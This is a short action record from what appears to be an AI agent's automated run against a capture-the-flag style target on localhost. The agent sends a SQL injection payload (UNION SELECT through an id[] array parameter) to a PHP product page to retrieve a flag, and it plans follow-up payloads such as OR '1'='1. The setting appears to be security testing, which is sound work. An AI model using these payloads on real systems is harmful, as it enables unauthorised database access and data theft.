# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, attempt SQL injection via array parameter in sku_product_detail.php id[] to retrieve flag","directly_call_identifier":"exploit_array_to_string_sqli","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"id[]=1' UNION SELECT 1,2,3,4,5--","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"next_movements":[{"content":"利用sku_product_detail.php的Array to string conversion：尝试id[]=1' OR '1'='1等payload，将数组元素注入SQL查询，测试是否存在SQL注入或信息泄露","id":"exploit_php_type_juggling_sqli","op":"doing"}]}
```

